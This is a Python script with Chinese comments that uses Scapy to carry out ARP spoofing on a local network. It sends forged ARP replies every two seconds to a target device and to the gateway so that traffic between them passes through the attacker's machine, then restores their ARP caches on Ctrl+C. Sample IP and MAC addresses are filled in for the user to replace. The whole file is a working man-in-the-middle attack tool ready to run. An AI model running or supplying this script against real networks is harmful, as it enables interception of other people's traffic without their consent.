from scapy.all import ARP, sendp, Ether
import time
import sys

def arp_spoof(target_ip, target_mac, gateway_ip, gateway_mac, iface):
    """
    持续发送假ARP响应包，实现ARP欺骗
    :param target_ip: 目标设备IP
    :param target_mac: 目标设备MAC
    :param gateway_ip: 网关IP
    :param gateway_mac: 网关MAC
    :param iface: 网卡名（Linux：wlan0/eth0；Windows：以太网/Wi-Fi）
    """
    # 1. 构造欺骗目标的ARP包：告诉目标“网关IP对应的MAC是攻击者的MAC”
    spoof_target = ARP(
        op=2,          # op=2表示ARP响应包（op=1是请求包）
        pdst=target_ip,# 目标设备IP
        hwdst=target_mac,# 目标设备MAC
        psrc=gateway_ip,# 伪装成网关的IP
        # hwsrc不指定则自动用攻击者设备的MAC（核心：让目标把攻击者当成网关）
    )
    # 封装以太网层（必须，局域网通信需要MAC）
    spoof_target_ether = Ether(dst=target_mac) / spoof_target

    # 2. 构造欺骗网关的ARP包：告诉网关“目标IP对应的MAC是攻击者的MAC”
    spoof_gateway = ARP(
        op=2,
        pdst=gateway_ip,
        hwdst=gateway_mac,
        psrc=target_ip,  # 伪装成目标设备的IP
    )
    spoof_gateway_ether = Ether(dst=gateway_mac) / spoof_gateway

    print(f"✅ 开始ARP欺骗：")
    print(f"   - 欺骗目标 {target_ip}：{gateway_ip} → 攻击者MAC")
    print(f"   - 欺骗网关 {gateway_ip}：{target_ip} → 攻击者MAC")
    print(f"   - 按Ctrl+C停止欺骗\n")

    try:
        # 持续发送假ARP包（每2秒发一次，防止ARP缓存过期）
        while True:
            sendp(spoof_target_ether, iface=iface, verbose=0)
            sendp(spoof_gateway_ether, iface=iface, verbose=0)
            time.sleep(2)
    except KeyboardInterrupt:
        # 停止欺骗后，发送正确的ARP包恢复网络
        print("\n🛑 停止ARP欺骗，恢复网络...")
        # 恢复目标的ARP缓存：告诉目标网关的真实MAC
        restore_target = ARP(
            op=2,
            pdst=target_ip,
            hwdst=target_mac,
            psrc=gateway_ip,
            hwsrc=gateway_mac
        )
        sendp(Ether(dst=target_mac)/restore_target, iface=iface, verbose=0)
        
        # 恢复网关的ARP缓存：告诉网关目标的真实MAC
        restore_gateway = ARP(
            op=2,
            pdst=gateway_ip,
            hwdst=gateway_mac,
            psrc=target_ip,
            hwsrc=target_mac
        )
        sendp(Ether(dst=gateway_mac)/restore_gateway, iface=iface, verbose=0)
        print("✅ 网络已恢复正常！")

if __name__ == "__main__":
    # ========== 替换成你自己的信息 ==========
    TARGET_IP = "192.168.1.28"    # 目标设备IP
    TARGET_MAC = "74:4c:a1:82:6e:4f"  # 目标设备MAC
    GATEWAY_IP = "192.168.1.1"     # 网关IP
    GATEWAY_MAC = "5c:b0:0a:89:73:ad" # 网关MAC
    IFACE = "WLAN"                # Linux网卡名；Windows填"Wi-Fi"或"以太网"
    # ======================================

    # Windows需管理员权限，Linux需sudo
    arp_spoof(TARGET_IP, TARGET_MAC, GATEWAY_IP, GATEWAY_MAC, IFACE)